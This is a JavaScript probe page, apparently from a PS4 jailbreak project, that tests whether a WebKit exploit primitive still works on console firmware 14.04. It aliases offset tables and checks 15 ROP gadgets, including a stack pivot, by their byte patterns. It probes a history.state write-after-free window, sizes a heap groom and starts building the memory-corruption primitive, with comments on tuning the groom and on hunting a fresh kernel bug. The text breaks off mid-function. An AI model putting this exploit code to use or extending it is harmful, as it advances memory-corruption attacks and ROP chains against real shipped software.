/*
    probe1404.js -- does the WebKit primitive still land on firmware 14.04?

    This page answers one question and nothing else: can the slopkit primitive
    (core.js + mem.js) still be built on 14.04, and do every one of the 15
    WebKit gadgets sit where the 14.02 table says they do?

    It writes nothing to the kernel. The only memory it touches is inside this
    web process. It opens /dev/apm once per node to see whether the substrate
    Afterglow needs is still present, and closes each descriptor immediately --
    the bug needs two descriptors on one unit, and this page never makes two.

    Five outcomes:

      PROBE-PASS           primitive landed, gadgets verified, the syscall gate
                           returns real values. 14.04 is a three-table port.
      PROBE-WEBKIT-MOVED   primitive landed, some gadgets are not where the
                           table says, or one is unaccounted for. The report
                           carries their real RVAs, so the table can be
                           corrected from this page alone.
      PROBE-SYSCALL-FAIL   primitive landed and every gadget verified, but no
                           syscall returned. libkernel's base or stub layout
                           moved; the report prints both candidate bases.
      PROBE-NO-MEMORY      the web process could not spare 8 MB, so nothing was
                           attempted. Close the browser application and reopen
                           it -- earlier runs are still holding memory.
      PROBE-PRIMITIVE-FAIL the primitive did not land. Either the WebKit bug
                           was patched, or the web process is full: restart the
                           browser once before drawing that conclusion.
      PROBE-STATE-COPY     stage 0e watched the array history.state returns and
                           it is an independent copy. The write-after-free
                           window this primitive needs is not present, so no
                           drain, slab or attempt count can land stage 1.

    After the gate works, the page enumerates every syscall stub physically
    present in libkernel. That list is the kernel attack surface available from
    the browser process, and it is the starting point for hunting a fresh
    14.04 kernel bug.
*/

/*
    GitHub Pages serves Cache-Control: max-age=600. A console that loaded this
    page recently will run the previous build for ten minutes after a deploy,
    with no indication that it is doing so -- which cost a hardware run once
    already. Every module is therefore imported with the build id in the query
    string, and the id is printed in the header.

    Bump BUILD here and the script src in probe1404.html together. If the two
    ever disagree, the header shows it.
*/
import { establishPrimitive, attemptLadder } from "./core.js?v=r23";
import { installWindowP, pairStatus } from "./mem.js?v=r23";
import { int64 } from "./int64.js?v=r23";
import { PS4 } from "./ps4_offsets.js?v=r23";

const BUILD = "r23";

/* ------------------------------------------------------------------ report */

const params = new URLSearchParams(location.search);
const outEl = document.getElementById("out");
const stateEl = document.getElementById("state");
const lines = [];

/*
    The footer shows the build the page actually loaded, not the one the server
    has. A console that ran this page in the last ten minutes gets the previous
    build out of cache and has no way to tell -- so the build id goes somewhere
    visible rather than only into the scrollback.
*/
try {
  const buildEl = document.getElementById("build");
  if (buildEl) buildEl.textContent = "build " + BUILD;
} catch (e) {
  /* no footer -- not worth failing a run over */
}

/*
    A scan that walks past a module's last mapping does not throw -- it takes
    the whole web process down, and the report goes with it. So every few
    chunks the scan writes its position to storage. The next load reads it and
    says exactly how far the previous run got, which turns a crash into a
    measurement instead of a dead end.
*/
const CHECKPOINT_KEY = "probe1404.scan";

/*
    The checkpoint above records where a sweep died. This one records what the
    run had actually said when it died, because a crash mid-primitive does not
    leave a partial report -- it leaves a blank page, and a blank page tells us
    nothing about which stage killed it.

    Every line is written through to storage as it is produced. The last thing
    saved is therefore the last thing that happened, so a run that dies can be
    read back with ?report=1 instead of being lost.
*/
const REPORT_KEY = "probe1404.report";
const REPORT_EVERY = 1; /* every line -- storage on the console is cheap, a lost run is not */
let savedAt = 0;
let reportStarted = false;
let reportBroken = false;
let persistEnabled = true;

function persistReport(final) {
  if (reportBroken || !persistEnabled) return;
  /*
      The first line always writes. A run that dies in the primitive never
      reaches twenty lines, and that is exactly the run whose log is worth
      having -- the build id, the user agent and the last stage it named.

      Every line after that writes too. An earlier build batched them every
      five and a hardware run still came back with a single line saved, which
      is worse than no log at all: it looks like a report and contains
      nothing. A few hundred small writes cost nothing next to a run.
  */
  if (!final && reportStarted && lines.length - savedAt < REPORT_EVERY) return;
  savedAt = lines.length;
  reportStarted = true;
  try {
    /*
        Storage on the console is small and a rewrite costs real time, so only
        the tail is kept. 200 lines is more than any run has produced, and if a
        longer one ever appears the interesting end is the part that survives.
    */
    const tail = lines.length > 200 ? lines.slice(lines.length - 200) : lines;
    localStorage.setItem(
      REPORT_KEY,
      JSON.stringify({
        build: BUILD,
        at: Date.now(),
        final: !!final,
        lines: tail,
      }),
    );
  } catch (e) {
    /* storage refused -- stop trying, and say so once so the log is honest */
    reportBroken = true;
    if (outEl) {
      outEl.textContent =
        lines.join("\n") + "\n    (could not persist the log -- storage refused)";
    }
  }
}

const STUBS_KEY = "probe1404.stubs";

/*
    A sweep that finds stubs and then dies takes its findings with it, because
    they only ever lived in a Map. The next load then starts from zero and
    re-reads the same bytes to learn the same thing.

    Writing the table through as it grows means a crashed run still leaves its
    census behind, and a later run can say "the previous one got this far"
    instead of pretending nothing happened.
*/
function saveStubs(stubs) {
  try {
    const flat = [];
    stubs.forEach(function (rva, num) {
      flat.push([num, rva]);
    });
    localStorage.setItem(
      STUBS_KEY,
      JSON.stringify({ build: BUILD, at: Date.now(), stubs: flat }),
    );
  } catch (e) {
    /* quota or storage disabled -- not worth failing a run over */
  }
}

function loadStubs() {
  try {
    const raw = localStorage.getItem(STUBS_KEY);
    if (!raw) return null;
    const saved = JSON.parse(raw);
    if (!saved || !saved.stubs || !saved.stubs.length) return null;
    return saved;
  } catch (e) {
    return null;
  }
}

function say(s) {
  lines.push(String(s));
  if (lines.length > 900) lines.splice(0, lines.length - 900);
  if (outEl) {
    outEl.textContent = lines.join("\n");
    outEl.scrollTop = outEl.scrollHeight;
  }
  persistReport(false);
}

function verdict(code, detail) {
  say("");
  say("================================================================");
  say("  " + code + (detail ? "   " + detail : ""));
  say("================================================================");
  if (stateEl) {
    stateEl.textContent = code;
    stateEl.className = code.indexOf("PASS") >= 0 ? "ok" : "bad";
  }
  persistReport(true);
}

/*
    ?report=1 prints the previous run's log and does not build anything. It is
    the only way to read a run that died, and it costs no memory, so it can be
    loaded on a console that has just crashed.
*/
function showSavedReport() {
  /*
      Reading a report must not write one. say() persists as it goes, so
      without this the act of viewing a saved report would overwrite it with
      the four header lines of the viewer -- and the next look would show
      those instead of the run. It also stops a viewer tab from clobbering a
      probe tab that is still running in the same process.
  */
  persistEnabled = false;

  let saved = null;
  try {
    saved = JSON.parse(localStorage.getItem(REPORT_KEY) || "null");
  } catch (e) {
    saved = null;
  }
  if (!saved || !saved.lines) {
    say("no saved report -- this browser has not run the probe yet");
    if (stateEl) {
      stateEl.textContent = "no report";
      stateEl.className = "bad";
    }
    return;
  }
  say("saved report -- build " + saved.build);
  say("saved " + new Date(saved.at).toISOString() +
    (saved.final ? "  (run finished)" : "  (run did NOT finish -- this is where it died)"));
  say("");
  for (let i = 0; i < saved.lines.length; i++) say(saved.lines[i]);
}

function hex(n) {
  return "0x" + (n >>> 0).toString(16);
}

/* ------------------------------------------------------- the 14.04 alias */

/*
    14.04 is absent from ps4_offsets.js. Alias it to 14.02 at runtime rather
    than editing the table, so the assumption is visible in one place and the
    upstream file stays untouched.

    The assumption is safe to make because every address derived from it is
    compared byte-for-byte against the live module before it is used. A wrong
    table produces PROBE-WEBKIT-MOVED, not a crash.
*/
const ALIAS_FROM = "14.02";
const FW_KEY = "14.04";

if (!PS4[FW_KEY]) {
  PS4[FW_KEY] = Object.assign({}, PS4[ALIAS_FROM], {
    alias_of: ALIAS_FROM + "-assumed",
    fw_status:
      "state=14.04-probe webkit=assumed-" +
      ALIAS_FROM +
      " every-address-checked-at-runtime",
  });
}

const off = PS4[FW_KEY];
if (!off) {
  verdict("PROBE-TABLE-MISSING", FW_KEY);
  throw new Error("probe1404: no offset table for " + FW_KEY);
}

say("probe1404 -- WebKit gate for firmware " + FW_KEY);
say("build    " + BUILD);
say("table    " + (off.alias_of || "native"));
say("ua       " + navigator.userAgent);
say("");

/* ------------------------------------------------------- gadget table */

/*
    Exactly the 15 gadgets jb.js checks, in jb.js's order, with jb.js's
    patterns. A null entry is a wildcard and is skipped in the compare.
*/
const WEBKIT_GADGETS = [
  ["POP_RDI_RET", off.wk_POP_RDI_RET, [0x5f, 0xc3]],
  ["POP_RSI_RET", off.wk_POP_RSI_RET, [0x5e, 0xc3]],
  ["POP_RDX_RET", off.wk_POP_RDX_RET, [0x5a, 0xc3]],
  ["POP_RCX_RET", off.wk_POP_RCX_RET, [0x59, 0xc3]],
  ["POP_R8_RET", off.wk_POP_R8_RET, [null, 0x58, 0xc3]],
  ["POP_R9_RET", off.wk_POP_R9_RET, [null, 0x59, 0xc3]],
  ["POP_RAX_RET", off.wk_POP_RAX_RET, [0x58, 0xc3]],
  ["LEAVE_RET", off.wk_LEAVE_RET, [0xc9, 0xc3]],
  [
    "MOV_RDI_RAX_RET",
    off.wk_MOV_QWORD_PTR_RDI_RAX_RET,
    [0x48, 0x89, 0x07, 0xc3],
  ],
  ["G0", off.wk_MOV_RDI_RSI_30_CALL, [0x48, 0x8b, 0x7e, 0x30]],
  ["G1", off.wk_POP_RAX_MOV_RAX_JMP_18, [0x58, 0x48, 0x8b, 0x07]],
  ["G2", off.wk_PUSH_RBP_MOV_RBP_RSP_10, [0x55, 0x48, 0x89, 0xe5]],
  ["G3", off.wk_MOV_RDI_RAX_8_CALL_20, [0x48, 0x8b, 0x78, 0x08]],
  [
    "G4",
    off.wk_MOV_RDX_RAX_18_CALL_10,
    [0x48, 0x8b, 0x50, off.pivot_view_sp],
  ],
  ["G5", off.wk_PUSH_RDX_POP_RSP_RET, [0x52, 0x5c, 0xc3]],
];

/* ------------------------------------------------------- byte helpers */

/*
    window.p exposes read1/read2/read4/read8, leakval and -- added here --
    readInto. The bulk path is the one that matters: readInto moves a whole
    carrier window (0x100 bytes) per aim, while an 8-byte loop would cost 32
    times as many round-trips through the primitive.

    One buffer is reused for every call. The console's web process has a hard
    memory ceiling and the primitive already spends most of it, so a fresh
    Uint8Array per chunk is churn it cannot afford.
*/
let blockBuf = null;
function readBlock(p, addr, len) {
  if (!blockBuf || blockBuf.length < len) blockBuf = new Uint8Array(len);
  const view = blockBuf.length === len ? blockBuf : blockBuf.subarray(0, len);
  return p.readInto(view, addr, len);
}

function matches(p, at, pattern) {
  for (let i = 0; i < pattern.length; i++) {
    const want = pattern[i];
    if (want === null) continue;
    let got;
    try {
      got = p.read1(at.add32(i));
    } catch (e) {
      return false;
    }
    if (got !== want) return false;
  }
  return true;
}

function concreteBytes(pattern) {
  let n = 0;
  for (let i = 0; i < pattern.length; i++) if (pattern[i] !== null) n++;
  return n;
}

/*
    Look for a pattern within +-span bytes of where the table says it should
    be. Only reported as a move when the pattern has enough concrete bytes to
    be unique and exactly one hit came back; anything else is AMBIGUOUS and is
    treated as a miss, because guessing an address is how a console dies.
*/
function relocate(p, base, centerRva, pattern, span) {
  const n = span * 2;
  const start = centerRva - span;
  if (start < 0) return { hits: [], why: "span underflows module start" };

  let buf;
  try {
    buf = readBlock(p, base.add32(start), n);
  } catch (e) {
    return { hits: [], why: "read failed: " + (e && e.message) };
  }

  const hits = [];
  const plen = pattern.length;
  for (let i = 0; i + plen <= n; i++) {
    let ok = true;
    for (let k = 0; k < plen; k++) {
      const want = pattern[k];
      if (want === null) continue;
      if (buf[i + k] !== want) {
        ok = false;
        break;
      }
    }
    if (ok) {
      hits.push(start + i);
      if (hits.length > 4) break;
    }
  }
  return { hits: hits, why: null };
}

/* ------------------------------------------------------- the run */

async function main() {
  /* -- ?report=1: read the last run, build nothing ---------------------- */

  /*
      This has to come before the preflight and before any module work, so it
      can be loaded on a console that has just crashed and still return the
      answer. It allocates nothing and imports nothing.
  */
  if (params.get("report") === "1") {
    showSavedReport();
    return;
  }

  /* -- stage 0: memory measurement -------------------------------------- */

  /*
      The PS4 browser runs one web process for every page it has shown, and
      that process is not recycled on navigation. Each run of this page builds
      a primitive -- socket spray, groom, forged cell -- and never tears it
      down, because tearing it down is not something a read primitive can do
      safely. After a few runs the process is full, and what that looks like is
      "There is not enough free system memory" followed by every placement
      attempt throwing.

      Retrying in that state is worse than useless: each attempt allocates more
      than the last. So measure before allocating anything large.

      The old check asked for 256 KB and printed "OK", which is a check that
      cannot fail in any state worth diagnosing -- a process with 300 KB left
      is starved and the check says fine. What follows measures the real
      ceiling and compares it against what the groom actually asks for, so a
      miss is reported as a number instead of a mystery.

      ?preflight=0 skips both checks. ?force=1 runs the primitive even when the
      measurement says there is not enough room.
  */
  const PREFLIGHT_KB = 256;
  if (params.get("preflight") !== "0") {
    say("[0] memory preflight");
    let headroom = true;
    let preflightBuf = null;
    try {
      preflightBuf = new ArrayBuffer(PREFLIGHT_KB << 10);
      const touch = new Uint8Array(preflightBuf);
      touch[0] = 1;
      touch[touch.length - 1] = 1;
    } catch (e) {
      headroom = false;
    }
    preflightBuf = null;

    if (!headroom) {
      say("    REFUSED -- " + PREFLIGHT_KB + " KB could not be allocated");
      say("");
      say("    The web process has nothing left. Closing the browser is what");
      say("    frees the process -- hold PS, Close Application, reopen.");
      verdict("PROBE-NO-MEMORY", "web process starved -- close the application");
      return;
    }
    say("    OK -- " + PREFLIGHT_KB + " KB allocatable");
  } else {
    say("[0] memory preflight skipped (?preflight=0)");
  }

  /* -- stage 0b: the groom geometry ------------------------------------- */

  /*
      These defaults are core.js's own, repeated here rather than imported:
      core.js exports the primitive, not its geometry, and the numbers are part
      of the bug, not of the interface. The ?g=key:value overrides are read the
      same way core.js reads them, so the figure printed here is the figure the
      groom will actually use.

      The two graph arrays are included because they are allocated before the
      groom and stay live through it: a 0x50001-slot array, a 0xfffd-slot
      filler array, and 65534 empty objects. The object figure is an estimate
      -- a JSCell plus properties is around forty bytes on this build -- and it
      is labelled as one.
  */
  const GEO = (function () {
    const out = {};
    try {
      const q = new URLSearchParams(location.search).getAll("g");
      for (const item of q) {
        const kv = item.split(":");
        const n =
          kv[1] && kv[1].indexOf("0x") === 0
            ? parseInt(kv[1], 16)
            : parseInt(kv[1], 10);
        if (kv[0] && n > 0) out[kv[0]] = n;
      }
    } catch (e) {}
    return out;
  })();
  const geo = (k, d) => (typeof GEO[k] === "number" ? GEO[k] : d);

  const GROOM_BYTES =
    geo("drain", 512) * geo("drainsz", 0x10000) +
    geo("slab", 0x400000) +
    geo("bfly", 0x81000) * 2 +
    geo("sep", 0x10000) +
    geo("early", 0x70000) +
    geo("guard", 0x90000) +
    geo("pred", 0x80000) +
    geo("final", 0x80000);

  /* 0x50001 slots + 0xfffd slots at eight bytes, plus ~40 bytes per filler */
  const GRAPH_BYTES = 0x50001 * 8 + 0xfffd * 8 + 65534 * 40;
  const NEED_BYTES = GROOM_BYTES + GRAPH_BYTES;

  const mb = (n) => (n / 1048576).toFixed(1) + " MB";

  /* -- stage 0c: can this WebKit round-trip the state object? ------------ */

  /*
      The groom's first stage is not an allocation. It is a
      history.replaceState() of a graph whose exact shape matters, followed by
      history.state, which deserialises it. If that round trip cannot happen on
      an idle page then nothing downstream can work, and the failure looks
      exactly like a heap miss -- which is what a hardware run reported:

          SSV-PLACEMENT-MISS [1] TypeError:Unable to deserialize data.

      That throw is core.js:942, history.state, before readBytes() has ever
      touched the carrier.

      r15 measured it and killed the size theory outright: the exact graph
      failed, and so did every filler count down to 0xff -- 255 objects, a few
      kilobytes. Nothing about that is a limit. It is the *content*.

      r16 walked the graph apart and named it. On 14.04:

          exact (Number)  OK    len=65536   refs=true  ctrl=-64000
          exact (BigInt)  FAILED len=-327681 refs=false ctrl=-

      One slot, one value, and the array comes back with a negative length and
      no reference identity. replaceState accepts it and history.state throws
      on the way out, which is a serialiser writing a tag its own deserialiser
      cannot parse. core.js no longer puts a BigInt in the graph.

      The variants stay so every future run re-proves it rather than trusting a
      commit message, and so a different firmware shows up as a different
      column instead of a mystery:

          exact     core.js's graph as it is now, Number in the filler
          bigint    the same graph with 1n << 40n, the r16 finding
          no-filler outer[0] = null, isolates the nested array
          minimal   a plain object, isolates the shape from the bulk

      Every branch reports the shape it actually got back, so a mismatch is
      never reported as a bare "FAILED" with no numbers attached.

      ?hist=0 skips it.
  */
  const HIST_REF = { marker: 0x51515151, kind: "serialized-reference" };
  const HIST_SENTINEL = -64000;
  const HIST_BIGINT_VALUE = 1099511627776; /* 1n << 40n, as a number */

  function histShape(s) {
    const out = { cls: Object.prototype.toString.call(s) };
    if (s === null || typeof s !== "object") return out;
    try {
      out.len = s.length === undefined ? "-" : s.length;
      out.refs = s[1] === s[2];
      out.ctrl = s[0xffff] === undefined ? "-" : s[0xffff];
      out.first = s[0] === null || s[0] === undefined ? "-" : typeof s[0];
      out.firstLen =
        s[0] && typeof s[0].length === "number" ? s[0].length : "-";
      out.first0 = s[0] && s[0].length ? typeof s[0][0] : "-";
    } catch (e) {
      out.shapeError = e.name + ": " + e.message;
    }
    return out;
  }

  function histFiller(count, first) {
    const f = new Array(count);
    f[0] = first;
    for (let i = 1; i < count; i++) f[i] = {};
    return f;
  }

  const HIST_VARIANTS = [
    {
      /* core.js's graph as it is now: a Number in the filler's first slot. */
      name: "exact",
      build: function () {
        const outer = new Array(0x10000);
        outer[0] = histFiller(0xfffd, HIST_BIGINT_VALUE);
        outer[1] = HIST_REF;
        outer[2] = HIST_REF;
        outer[0xffff] = HIST_SENTINEL;
        return outer;
      },
      check: function (h) {
        return h.len === 0x10000 && h.refs === true && h.ctrl === HIST_SENTINEL;
      },
    },
    {
      /*
          The graph as it was before r17, differing only by that one slot. On
          14.04 this is the variant that fails, which is the whole finding --
          keeping it in the list means every future run re-proves the diagnosis
          instead of trusting a commit message.
      */
      name: "bigint",
      build: function () {
        const outer = new Array(0x10000);
        outer[0] = histFiller(0xfffd, 1n << 40n);
        outer[1] = HIST_REF;
        outer[2] = HIST_REF;
        outer[0xffff] = HIST_SENTINEL;
        return outer;
      },
      check: function (h) {
        return h.len === 0x10000 && h.refs === true && h.ctrl === HIST_SENTINEL;
      },
    },
    {
      name: "no-filler",
      build: function () {
        const outer = new Array(0x10000);
        outer[0] = null;
        outer[1] = HIST_REF;
        outer[2] = HIST_REF;
        outer[0xffff] = HIST_SENTINEL;
        return outer;
      },
      check: function (h) {
        return h.len === 0x10000 && h.refs === true && h.ctrl === HIST_SENTINEL;
      },
    },
    {
      name: "minimal",
      build: function () {
        return {
          a: 1,
          b: HIST_REF,
          c: HIST_REF,
          d: HIST_SENTINEL,
        };
      },
      check: function (h) {
        return h.cls === "[object Object]";
      },
    },
  ];

  function histProbe(v) {
    let g;
    try {
      g = v.build();
    } catch (e) {
      return { ok: false, why: "build " + e.name + ": " + e.message };
    }

    try {
      history.replaceState(g, "");
    } catch (e) {
      g = null;
      return { ok: false, why: "replaceState " + e.name + ": " + e.message };
    }
    g = null;

    let s;
    try {
      s = history.state;
    } catch (e) {
      return { ok: false, why: "history.state " + e.name + ": " + e.message };
    }
    if (s === null) return { ok: false, why: "state came back null" };

    const shape = histShape(s);
    s = null;
    return { ok: v.check(shape), shape: shape };
  }

  function histReport(r) {
    if (!r.shape) return r.why;
    const h = r.shape;
    return (
      h.cls +
      " len=" + h.len +
      " refs=" + h.refs +
      " ctrl=" + h.ctrl +
      " first=" + h.first +
      " firstLen=" + h.firstLen +
      " first0=" + h.first0 +
      (h.shapeError ? " shapeError=" + h.shapeError : "")
    );
  }

  if (params.get("hist") === "1") {
    say("[0c] history state round-trip -- which part of the graph breaks?");
    const results = {};
    for (const v of HIST_VARIANTS) {
      const r = histProbe(v);
      results[v.name] = r;
      say(
        "    " + v.name.padEnd(18) + (r.ok ? "OK      " : "FAILED  ") + histReport(r),
      );
      /* free the stored copy before the next variant allocates its own */
      try {
        history.replaceState(null, "");
      } catch (e) {}
    }

    const exact = results["exact"];
    const big = results["bigint"];
    const noFill = results["no-filler"];
    const min = results["minimal"];

    say("");
    if (exact.ok && big && !big.ok) {
      say("    The fix holds. The graph with a Number round-trips and the same");
      say("    graph with the BigInt does not, so the deserialiser is the");
      say("    difference and it is now out of the way. core.js uses the Number.");
      say("");
      say("    A stage 1 miss from here is placement, not the format. Tune");
      say("    ?g=slab: or ?g=pred:, one per run.");
    } else if (exact.ok && big && big.ok) {
      say("    Both variants round-trip, so this browser is not the one that");
      say("    breaks on BigInt. Nothing to see here -- the fix is harmless and");
      say("    the next question is placement.");
    } else if (!exact.ok && big && big.ok) {
      say("    The Number variant failed and the BigInt one passed, which is the");
      say("    opposite of the 14.04 result. That points at the graph's size in");
      say("    the serialised buffer rather than the value, so the filler count");
      say("    is the lever.");
    } else if (!exact.ok && noFill.ok) {
      say("    The filler array is the break, not the scalar inside it: the same");
      say("    outer array with outer[0] = null round-trips, and with the");
      say("    0xfffd-slot filler it does not. The deserialiser is choking on the");
      say("    nested array.");
    } else if (!exact.ok && min.ok) {
      say("    Only the size of the graph breaks it. The minimal object round-trips");
      say("    with the same reference pair and the same sentinel, so the");
      say("    deserialiser is fine with the shape and refuses the bulk.");
    } else if (!min.ok) {
      say("    Even the minimal object fails. history state is broken on this page");
      say("    for anything but the simplest value, which is not a graph problem --");
      say("    the primitive needs a first stage that does not go through");
      say("    replaceState at all.");
    }
    say("");
    say("    ReplaceState stored every variant that reported a shape, so the");
    say("    write side is fine in all of them. The failures above are reads.");

    /*
        The question the hardware run left open.

        stage 1 got the stored graph straight back -- len=0x10000, refs=true --
        after a groom that frees a 4 MB slab and four holes and refills one of
        them with 512 KB of fake pointers. If that refill had touched the
        serialised buffer, the read could not have returned the stored graph.

        Either the buffer was never freed, or it was freed and the read did not
        re-deserialise it. The second one has a one-line test: read the state
        twice and compare identity. A memoised state object hands back the same
        reference forever, and no amount of heap work can change what it says.
    */
    say("");
    say("[0c2] does history.state re-deserialise, or hand back one cached object?");
    let memoised = null;
    let freshAfterStore = null;
    try {
      const g1 = HIST_VARIANTS[0].build();
      history.replaceState(g1, "");
      const r1 = history.state;
      const r2 = history.state;
      memoised = r1 === r2;
      say(
        "    two reads of one stored graph  same-object=" + memoised +
          "  len=" + (r1 && r1.length),
      );

      const g2 = HIST_VARIANTS[0].build();
      history.replaceState(g2, "");
      const r3 = history.state;
      freshAfterStore = r3 !== r1;
      say(
        "    a second stored graph         new-object=" + freshAfterStore +
          "  len=" + (r3 && r3.length),
      );
    } catch (e) {
      say("    memo test threw: " + e.name + ": " + e.message);
    }

    say("");
    if (memoised === true) {
      say("    Memoised. history.state hands back the same object every read, so");
      say("    only the FIRST read after a store can ever see a buffer that was");
      say("    freed and refilled underneath it.");
      say("");
      say("    That is exactly what the primitive uses, and it means the order");
      say("    matters more than the geometry: any read of history.state before");
      say("    the groom primes the cache and the critical read then returns the");
      say("    object built from the untouched graph.");
      say("");
      say("    This stage is such a read. Add ?hist=0 to the URL that is meant to");
      say("    land the primitive, and the groom gets an unprimed state.");
    } else if (memoised === false) {
      say("    Not memoised. Each read deserialises afresh, so a freed and");
      say("    refilled buffer would show up on any read, and the order does not");
      say("    matter. The miss is placement: ?mem=1 through ?mem=5, or ?g= one");
      say("    knob at a time.");
    } else {
      say("    The memo test did not complete, so it says nothing either way.");
    }
    try {
      history.replaceState(null, "");
    } catch (e) {}
  } else {
    say("[0c] history round-trip skipped -- the diagnostics themselves prime the cache");
  }

  /* -- stage 0e: does the state array keep pointing at freed memory? ----- */

  const aliasSummary = {
    ran: false,
    aliased: false,
    note: "skipped (?alias=0)",
  };

  if (params.get("alias") !== "0") {
    say("");
    say("[0e] does history.state's array keep pointing at a freed buffer?");

    /*
        Every round so far has assumed one property of this browser: that the
        array history.state hands back can still reference memory which is
        freed again while the array is live. That freed-then-refilled window
        is the primitive. If this build copies instead, no drain, no slab and
        no 44 MB groom can ever land it, and the length miss is the firmware
        rather than the tuning.

        The test needs no groom. Store a dense graph, read it, drop or replace
        the stored state, then refill the heap with a value that cannot be
        confused with a real element. If the array aliases the freed buffer,
        its own elements turn into that value and say so.
    */
    const ALIAS_VALUE = 1337.25;
    const aliasRun = function (how) {
      const n = 0x10000;
      const g = new Array(n);
      for (let i = 0; i < n; i++) g[i] = i + 0.5;

      history.replaceState(g, "");
      const arr = history.state;
      const probes = [0, 0x100, 0x8000, n - 1];
      const before = probes.map(function (i) {
        return arr[i];
      });

      if (how === "null") {
        history.replaceState(null, "");
      } else {
        const small = new Array(8);
        for (let i = 0; i < small.length; i++) small[i] = i;
        history.replaceState(small, "");
      }

      const sizes = [0x1000, 0x8000, 0x10000, 0x20000];
      const tank = [];
      let hitAt = -1;
      let hitSize = 0;
      for (let s = 0; s < sizes.length; s++) {
        for (let k = 0; k < 2; k++) {
          const t = new Array(sizes[s]);
          for (let i = 0; i < t.length; i++) t[i] = ALIAS_VALUE;
          tank.push(t);
          for (let p = 0; p < probes.length; p++) {
            if (arr[probes[p]] === ALIAS_VALUE) {
              hitAt = probes[p];
              hitSize = sizes[s];
              break;
            }
          }
          if (hitAt >= 0) break;
        }
        if (hitAt >= 0) break;
      }

      const after = probes.map(function (i) {
        return arr[i];
      });
      tank.length = 0;
      return { before: before, after: after, hitAt: hitAt, hitSize: hitSize };
    };

    const fmt = function (v) {
      return typeof v === "number" ? String(v) : String(v);
    };

    const hits = [];
    for (const how of ["null", "replace"]) {
      let r = null;
      try {
        r = aliasRun(how);
      } catch (e) {
        say("    " + how.padEnd(8) + " threw: " + e.name + ": " + e.message);
        continue;
      }
      say(
        "    " +
          how.padEnd(8) +
          " before " + r.before.map(fmt).join(" / ") +
          "  after " + r.after.map(fmt).join(" / "),
      );
      if (r.hitAt >= 0) {
        hits.push(how + "@" + r.hitAt + "/" + r.hitSize);
        say(
          "             ALIASED at index " + r.hitAt +
            " after a " + r.hitSize + "-slot refill",
        );
      }
    }

    aliasSummary.ran = true;
    if (hits.length > 0) {
      aliasSummary.aliased = true;
      aliasSummary.note = "ALIASED " + hits.join(" ");
    } else {
      aliasSummary.note = "COPY -- both orderings unchanged";
    }

    say("");
    say("    ALIASED anywhere above means the write-after-free window is still");
    say("    open on this firmware and the primitive's premise holds: the miss");
    say("    is the order the groom refills in, not the browser.");
    say("    Both lines unchanged means the read is a copy. Then no geometry");
    say("    can land stage 1 on this build.");
    say("    => " + aliasSummary.note);

    try {
      history.replaceState(null, "");
    } catch (e) {}
  }

  /* -- stage 0d: how much room is actually left -------------------------- */

  let available = 0;
  let measured = false;
  if (params.get("preflight") !== "0") {
    /*
        The ladder stops one chunk past what the groom needs, not at some
        round number. A measurement that keeps allocating after the answer is
        known is a measurement that can itself provoke the out-of-memory
        dialog, and a diagnostic that causes the fault is worse than none.
    */
    const CHUNK = 2 << 20;
    const CAP = NEED_BYTES + (16 << 20);
    const held = [];
    try {
      while (available < CAP) {
        const b = new ArrayBuffer(CHUNK);
        const t = new Uint8Array(b);
        t[0] = 1;
        t[t.length - 1] = 1;
        held.push(b);
        available += CHUNK;
      }
      measured = true; /* reached the cap without failing -- more than enough */
    } catch (e) {
      measured = true; /* failed here, so `available` is the real ceiling */
    }
    held.length = 0;

    say(
      "    groom needs " +
        mb(NEED_BYTES) +
        " (drain " +
        geo("drain", 512) +
        " x " +
        mb(geo("drainsz", 0x10000)) +
        ", slab " +
        mb(geo("slab", 0x400000)) +
        ", holes " +
        mb(GROOM_BYTES - geo("drain", 512) * geo("drainsz", 0x10000) - geo("slab", 0x400000)) +
        ", graphs ~" +
        mb(GRAPH_BYTES) +
        ")",
    );
    say(
      "    available  " +
        mb(available) +
        (measured && available >= CAP ? "+" : "") +
        (available >= NEED_BYTES
          ? "  -- room for the first attempt; the ladder's lighter profiles need " +
            mb(2573440)
          : "  -- NOT enough"),
    );

    if (available < NEED_BYTES && params.get("force") !== "1") {
      say("");
      say("    REFUSED before allocating. The groom would run out partway,");
      say("    which leaves the half-built heap in place and poisons the next");
      say("    load as well as this one.");
      say("");
      say("    Hold PS, Close Application, reopen the browser, load this page");
      say("    once. That frees the web process. It is not a console reboot.");
      say("    ?force=1 runs it anyway; ?g=drain:256 halves the drain.");
      verdict("PROBE-NO-ROOM", "need " + mb(NEED_BYTES) + ", have " + mb(available));
      return;
    }
  } else {
    say("[0d] measurement skipped (?preflight=0)");
  }

  /* -- stage 1: the primitive ------------------------------------------ */

  /*
      One attempt by default, not eight.

      A failed placement is not free: every attempt allocates a 0x50001-slot
      array, ~65534 filler objects and a set of drain buffers, and the garbage
      survives because the page cannot ask for a collection. Eight attempts on
      a heap that is already carrying six earlier runs is how a console ends up
      unable to place anything at all -- and the retry loop then reports that
      as eight failures, which looks like a firmware problem and is not.

      One attempt per load keeps the cost of a miss at one attempt, and the
      next load starts from a heap that is no worse than the last.
      ?attempts=N raises it back, for a console known to be clean.
  */
  const LADDER = attemptLadder();
  const ATTEMPTS = (function () {
    const q = parseInt(params.get("attempts") || "", 10);
    if (q > 0 && q <= 32) return q;
    return Math.min(2, LADDER.length);
  })();

  say("");
  say("[1] building the primitive (this is the slow, loud part)");
  say(
    "    " + ATTEMPTS + " attempts, geometry ladder: " +
      LADDER.slice(0, ATTEMPTS).map(function (n) {
        return n === 0 ? "default" : "mem" + n;
      }).join(" -> "),
  );
  let carrier;
  let lastThrow = null;
  let lastCompositionMiss = null;

  /*
      One row per attempt, so the last screen of the page is the whole answer
      and nobody has to scroll the log back to the top to read it.
  */
  const attemptRows = [];
  try {
    carrier = await establishPrimitive({
      maxAttempts: ATTEMPTS,
      onEvent: function (t, d, a) {
        /*
            The filter used to keep only FAIL/ERROR/THREW/RETRY/PASS/OK, which
            meant SSV-PLACEMENT-MISS -- the one event that carries the actual
            exception text for a placement failure -- was dropped, and the log
            showed a retry with no reason attached. Anything that names a miss
            or a placement is kept now, and ?verbose=1 keeps everything.
        */
        if (/PLACEMENT-MISS|LOAD-THREW/i.test(t) && d) lastThrow = d;
        if (/COMPOSITION-LENGTH-MISS|ZERO-HEADER-MISS/i.test(t) && d)
          lastCompositionMiss = d;

        if (t === "ATTEMPT-START" && d) {
          const g = /geometry=(.*?)-drain=/.exec(d);
          attemptRows.push({ geom: g ? g[1] : "?", len: null });
        } else if (/COMPOSITION-LENGTH-MISS/i.test(t) && d) {
          const l = /-len=0x([0-9a-f]+)/i.exec(d);
